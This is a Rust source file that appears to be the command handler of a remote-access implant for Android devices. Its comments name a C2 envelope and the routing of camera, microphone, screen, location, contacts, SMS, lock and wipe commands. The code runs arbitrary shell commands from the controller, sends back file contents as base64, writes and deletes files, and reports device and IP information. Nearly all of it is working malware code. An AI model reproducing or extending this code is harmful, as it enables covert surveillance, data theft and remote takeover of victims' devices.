// Command handler: takes a command payload (JSON) and produces a result payload.
// Runs native capabilities in-process (exec, file ops, device info via JNI).

use crate::jni_call::Jni;
use crate::json::{self, Value};
use std::process::Command as SysCommand;

/// Run a command; returns the JSON result payload as bytes.
/// `jni` is the Android bridge (only used on android target).
/// `id` is the C2 envelope id for Java-side result correlation.
#[allow(unused_variables)]
pub fn handle(cmd: &Value, jni: &Option<Jni>, id: &str) -> Vec<u8> {
    let action = cmd.get("action").and_then(|a| a.as_str()).unwrap_or("");
    match action {
        "ping" => json_result(Ok(obj(&[("pong", Value::Bool(true))]))),
        "exec" => exec(cmd, jni),
        "info" => info(jni),
        "file_read" => file_read(cmd),
        "file_list" => file_list(cmd),
        "file_write" => file_write(cmd),
        "file_delete" => file_delete(cmd),
        "net" => net_info(),
        _ => {
            // Not a native action → route to the Java Bridge (camera, mic, screen,
            // location, contacts, sms, lock, wipe, notif, app, etc.). Java does the
            // work and posts the result back via Bridge.postResult/postBin.
            #[cfg(target_os = "android")]
            {
                if let Some(j) = jni {
                    let mut m = cmd.clone();
                    if let Value::Obj(ref mut inner) = m {
                        inner.insert("id".to_string(), Value::Str(id.to_string()));
                    }
                    j.on_command(&crate::json::to_string(&m));
                    return json_result(Ok(obj(&[("routed", Value::Str(action.to_string()))])));
                }
            }
            json_result(Err(format!("unknown action: {}", action)))
        }
    }
}

#[allow(unused_variables)]
fn exec(cmd: &Value, jni: &Option<Jni>) -> Vec<u8> {
    let args = cmd.get("args");
    let shell_cmd = args.and_then(|a| a.get("cmd")).and_then(|c| c.as_str());
    match shell_cmd {
        Some(c) => {
            // On Android we route through the JNI helper (shell). On host we run via /bin/sh.
            #[cfg(target_os = "android")]
            {
                if let Some(j) = jni {
                    let (out, err, code) = j.exec_shell(c);
                    return json_result(Ok(obj(&[
                        ("stdout", Value::Str(out)),
                        ("stderr", Value::Str(err)),
                        ("code", Value::Num(code as f64)),
                    ])));
                }
                json_result(Err("no shell".into()))
            }
            #[cfg(not(target_os = "android"))]
            {
                let o = SysCommand::new("/bin/sh").arg("-c").arg(c).output();
                match o {
                    Ok(o) => json_result(Ok(obj(&[
                        ("stdout", Value::Str(String::from_utf8_lossy(&o.stdout).into_owned())),
                        ("stderr", Value::Str(String::from_utf8_lossy(&o.stderr).into_owned())),
                        ("code", Value::Num(o.status.code().unwrap_or(-1) as f64)),
                    ]))),
                    Err(e) => json_result(Err(e.to_string())),
                }
            }
        }
        None => json_result(Err("no cmd".into())),
    }
}

fn info(jni: &Option<Jni>) -> Vec<u8> {
    #[cfg(target_os = "android")]
    {
        if let Some(j) = jni {
            return j.device_info();
        }
        return br#"{"os":"android"}"#.to_vec();
    }
    #[cfg(not(target_os = "android"))]
    {
        let _ = jni;
        json_result(Ok(obj(&[
            ("os", Value::Str("host".into())),
        ])))
    }
}

fn file_read(cmd: &Value) -> Vec<u8> {
    let p = cmd.get("args").and_then(|a| a.get("path")).and_then(|c| c.as_str());
    let res: Result<Value, String> = match p {
        Some(p) => match std::fs::read(p) {
            Ok(b) => Ok(obj(&[
                ("path", Value::Str(p.into())),
                ("b64", Value::Str(crate::base64::encode_str(&b))),
                ("size", Value::Num(b.len() as f64)),
            ])),
            Err(e) => Err(e.to_string()),
        },
        None => Err("no path".into()),
    };
    json_result(res)
}

fn file_list(cmd: &Value) -> Vec<u8> {
    let p = cmd.get("args").and_then(|a| a.get("path")).and_then(|c| c.as_str()).unwrap_or("/");
    match std::fs::read_dir(p) {
        Ok(rd) => {
            let mut items = Vec::new();
            for e in rd.flatten() {
                let name = e.file_name().to_string_lossy().into_owned();
                let is_dir = e.path().is_dir();
                items.push(Value::Obj(
                    [("name".to_string(), Value::Str(name)), ("dir".to_string(), Value::Bool(is_dir))]
                        .into_iter().collect(),
                ));
            }
            json_result(Ok(obj(&[("path", Value::Str(p.into())), ("items", Value::Arr(items))])))
        }
        Err(e) => json_result(Err(e.to_string())),
    }
}

fn file_write(cmd: &Value) -> Vec<u8> {
    let args = cmd.get("args");
    let p = args.and_then(|a| a.get("path")).and_then(|c| c.as_str());
    let b64 = args.and_then(|a| a.get("b64")).and_then(|c| c.as_str());
    match (p, b64) {
        (Some(p), Some(b64)) => match crate::base64::decode(b64) {
            Some(b) => std::fs::write(p, b)
                .map(|_| json_result(Ok(obj(&[("path", Value::Str(p.into())), ("ok", Value::Bool(true))]))))
                .unwrap_or_else(|e| json_result(Err(e.to_string()))),
            None => json_result(Err("bad b64".into())),
        },
        _ => json_result(Err("no path/b64".into())),
    }
}

fn file_delete(cmd: &Value) -> Vec<u8> {
    let p = cmd.get("args").and_then(|a| a.get("path")).and_then(|c| c.as_str());
    match p {
        Some(p) => match std::fs::remove_file(p) {
            Ok(_) => json_result(Ok(obj(&[("path", Value::Str(p.into())), ("ok", Value::Bool(true))]))),
            Err(e) => json_result(Err(e.to_string())),
        },
        None => json_result(Err("no path".into())),
    }
}

fn net_info() -> Vec<u8> {
    json_result(Ok(obj(&[
        ("ip", Value::Str(localhost_ip())),
    ])))
}

fn localhost_ip() -> String {
    // Best-effort: bind a UDP socket to 0.0.0.0 and read local addr.
    use std::net::UdpSocket;
    match UdpSocket::bind("0.0.0.0:0") {
        Ok(s) => match s.connect("8.8.8.8:80") {
            Ok(_) => s.local_addr().map(|a| a.ip().to_string()).unwrap_or_else(|_| "0.0.0.0".into()),
            Err(_) => "0.0.0.0".into(),
        },
        Err(_) => "0.0.0.0".into(),
    }
}

fn json_result(r: Result<Value, String>) -> Vec<u8> {
    match r {
        Ok(v) => json::to_string(&v).into_bytes(),
        Err(e) => format!(r#"{{"ok":false,"error":"{}"}}"#, esc(&e)).into_bytes(),
    }
}

fn esc(s: &str) -> String {
    let mut o = String::new();
    for c in s.chars() {
        match c {
            '"' => o.push_str("\\\""),
            '\\' => o.push_str("\\\\"),
            '\n' => o.push_str("\\n"),
            '\r' => o.push_str("\\r"),
            c if (c as u32) < 0x20 => {}
            c => o.push(c),
        }
    }
    o
}

pub fn obj(pairs: &[(&str, Value)]) -> Value {
    Value::Obj(pairs.iter().map(|(k, v)| (k.to_string(), v.clone())).collect())
}
